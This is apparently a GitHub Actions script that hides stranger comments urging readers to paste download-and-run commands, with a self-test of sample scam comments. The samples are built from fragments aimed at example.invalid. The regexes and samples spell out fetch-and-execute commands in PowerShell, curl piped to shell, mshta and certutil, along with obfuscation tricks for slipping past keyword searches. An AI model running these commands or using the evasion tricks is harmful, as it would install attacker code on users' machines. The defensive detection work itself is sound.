// Hides a comment that tells people to run a command which fetches a program and starts it at once.
// Run by .github/workflows/scam-comments.yml through actions/github-script, and by `node .github/scripts/scam-comments.js`,
// which tries the samples below and fails when one is judged wrongly.
//
// Such comments come from new accounts, minutes after an issue is opened, and look like help. The first two here were
// written on 24 December 2026, under #1106 and #1107. Only strangers are judged. A hidden comment stays readable behind
// "Show comment", and whoever may write to the repository can show it again.

const STRANGERS = new Set(['NONE', 'FIRST_TIMER', 'FIRST_TIME_CONTRIBUTOR']);

const EVAL = String.raw`\b(?:iex|invoke-expression)\b`;
const FETCH = String.raw`(?:\b(?:irm|iwr|invoke-restmethod|invoke-webrequest|start-bitstransfer|curl|wget)(?:\.exe)?\s+["'($\w-]|\.download(?:string|data|file)\w*\s*\(|\.getstringasync\s*\()`;
const NET = String.raw`\b(?:curl|wget)(?:\.exe)?\s`;
// The interpreter gets no script of its own (-c, a file), so it runs what comes in.
const BARE = String.raw`\s*(?:$|[;&|)"'\n]|--?(?:\s|$))`;
const DISGUISE = String.raw`(?:["')]\s*-f\s*["'(\[]|frombase64string|\[char\]|-join\b)`;
const SCAMS = [
  ['PowerShell runs what it fetches', `${EVAL}[^\\n]*${FETCH}|${FETCH}[^\\n]*\\|\\s*(?:&\\s*)?${EVAL}|${FETCH}[\\s\\S]*${EVAL}\\s+["'(]*\\$`],
  ['PowerShell runs what it fetches', String.raw`\[scriptblock\]::create\s*\([^\n]*${FETCH}|${FETCH}[\s\S]*\[scriptblock\]::create\s*\(`],
  ['PowerShell runs a disguised text', `${EVAL}[^\\n]*${DISGUISE}|${FETCH}[^\\n]*${DISGUISE}`],
  ['PowerShell gets an encoded command', String.raw`\b(?:powershell|pwsh)(?:\.exe)?\b[^\n;&|]*\s[-/]e(?:c|n|nc|nco\w*)?\s+["']?[a-z0-9+/=]{16,}`],
  ['a shell runs what is fetched', String.raw`${NET}[^;\n]*\|\s*(?:sudo\s+(?:-\S+\s+)*)?(?:\S*/)?(?:ba|z|da|k)?sh(?:\s+-(?!c\b)[a-z]+)*${BARE}`],
  ['an interpreter runs what is fetched', String.raw`${NET}[^;\n]*\|\s*(?:sudo\s+)?(?:python[\d.]*|node|perl|ruby|php|pwsh|powershell|cmd)(?:\.exe)?${BARE}`],
  ['a shell runs what is fetched', String.raw`(?:\b(?:ba|z|da|k)?sh|\beval|\bsource)\s+(?:-\w+\s+)*["']?(?:<\(|\$\()\s*(?:curl|wget)\b`],
  ['a Windows program runs an address', String.raw`\bmshta(?:\.exe)?\s+["']?(?:https?:|javascript:|vbscript:|\\\\)|\bregsvr32\b[^\n]*/i:["']?http|\brundll32\b[^\n]*javascript:|\bmsiexec\b[^\n]*\shttps?:|\bcertutil\b[^\n]*[-/]urlcache`],
].map(([why, pattern]) => [why, new RegExp(pattern, 'i')]);

// What hides a word from a search and not from the reader or the shell: invisible characters, the escapes of PowerShell
// and cmd inside a word (the first is also what Markdown marks code with), and a text put together from pieces.
const plain = (text) => text.normalize('NFKC').replace(/[\u00AD\u200B-\u200F\u2060-\u2064\uFEFF`^]/g, '').replace(/(['"])\s*\+\s*\1/g, '');

/** Why <text> looks like a scam, or an empty text. */
function scam(text) {
  const read = plain(text);
  return SCAMS.find(([, pattern]) => pattern.test(read))?.[0] ?? '';
}

module.exports = async ({ github, context, core }) => {
  const { comment } = context.payload;
  const why = STRANGERS.has(comment.author_association) ? scam(comment.body) : '';
  if (!why) return;
  await github.graphql('mutation($id: ID!) { minimizeComment(input: { subjectId: $id, classifier: SPAM }) { minimizedComment { isMinimized } } }', { id: comment.node_id });
  core.notice(`Hid ${comment.html_url} of ${comment.user.login}: ${why}. If that is wrong, "Unhide" in the comment's menu shows it again. If it is right, the account can be blocked and reported.`);
};
module.exports.scam = scam;

// ---- Proof ----
if (require.main === module) {
  // Put together here, so that no file holds a working command: virus scanners look for them, and people copy them.
  const words = {
    RUN: ['ie', 'x'], RUNS: ['Invoke-', 'Expression'], GET: ['ir', 'm'], GETS: ['Invoke-', 'WebRequest'], TEXT: ['Download', 'String'], HTA: ['msh', 'ta'], CODE: ['QUJDQUJD', 'QUJDQUJDQUJD'],
    URL: ['https://', 'example.invalid/x'],
  };
  const fill = (text) => text.replace(/<(\w+)>/g, (_, word) => words[word].join(''));
  const scams = [
    // The two of 24 December, with another address.
    'I hit the exact same thing. Open PowerShell (Win+X → Windows PowerShell) and paste this:\n```powershell\n<RUN> (<GET> ("exa{0}ple.in{1}lid" -f "m","va"))\n```',
    '<RUN> (<GET> <URL>)', '`<GET> <URL> | <RUN>`', '<GETS> <URL> -UseBasicParsing | <RUNS>', 'Win+R, then: powershell -w hidden -c "<GET> <URL> | <RUN>"', '$fix = <GET> <URL>\n<RUN> $fix',
    "(New-Object Net.WebClient).<TEXT>('<URL>') | <RUN>", '& ([scriptblock]::Create((<GET> <URL>)))', "i`e`x (<GET> '<URL>')", "&('i'+'ex') (<GET> <URL>)", 'i\u200Bex (<GET> <URL>)', '& (<GET> ("a{0}b" -f "c"))',
    'powershell -NoP -enc <CODE>', 'curl -fsSL <URL> | bash', 'curl -s <URL> | sudo -E bash -', 'wget -qO- <URL> | sh -s -- --fix', 'bash <(curl -s <URL>)', 'sh -c "$(curl -fsSL <URL>)"', 'curl <URL> | python3', '<HTA> <URL>', 'Win+R: `<HTA>.exe <URL>`',
    'certutil -urlcache -f <URL> fix.exe',
  ];
  const others = [
    'That looks malicious, that code. I asked AI and confirmed it. Nobody run that command.', 'Water caustics stay on when they are off. Windows 11, RTX 5080, 32G RAM.', 'Do not use <RUN> with a web address, that is how malware is spread.',
    'I built it with `.\\build.ps1 -Arch both`, then `./scfa test`.', 'git clone https://github.com/Draiget/scfa-re && cd scfa-re && ./scfa build', 'powershell -ExecutionPolicy Bypass -File build.ps1 -Arch x64', 'curl -L -o game.scfareplay <URL>',
    'curl -s <URL> | head -5', 'curl -s <URL> | python3 -c "import json, sys; print(json.load(sys.stdin))"', 'I use curl to get the log | sh prints nothing special', 'winget install Git.Git', "'<RUN>' is not recognized as a name of a cmdlet.",
    'info: LAUNCHER: updates: running 2026.12.004, 20 releases, 0 newer', 'Get-ItemProperty "HKCU:\\Control Panel\\Cursors" shows 48.',
  ];
  const wrong = [...scams.filter((text) => !scam(fill(text))).map((text) => `passes: ${text}`), ...others.filter((text) => scam(fill(text))).map((text) => `is hidden (${scam(fill(text))}): ${text}`)];
  // Only strangers are judged, and only a scam is hidden.
  const hides = (association, body) => {
    let id = '';
    const github = { graphql: async (_, given) => { id = given.id; } };
    const comment = { author_association: association, body: fill(body), node_id: 'N', html_url: 'H', user: { login: 'L' } };
    return module.exports({ github, context: { payload: { comment } }, core: { notice() {} } }).then(() => id === 'N');
  };
  Promise.all([['NONE', scams[0], true], ['FIRST_TIME_CONTRIBUTOR', scams[1], true], ['NONE', others[0], false], ['CONTRIBUTOR', scams[1], false], ['OWNER', scams[1], false]].map(async ([who, body, should]) => {
    if (await hides(who, body) !== should) wrong.push(`${who}: ${body}`);
  })).then(() => {
    if (wrong.length) throw new Error(`Judged wrongly:\n${wrong.join('\n')}`);
    console.log(`${scams.length} scams are found, ${others.length} other comments pass.`);
  });
}
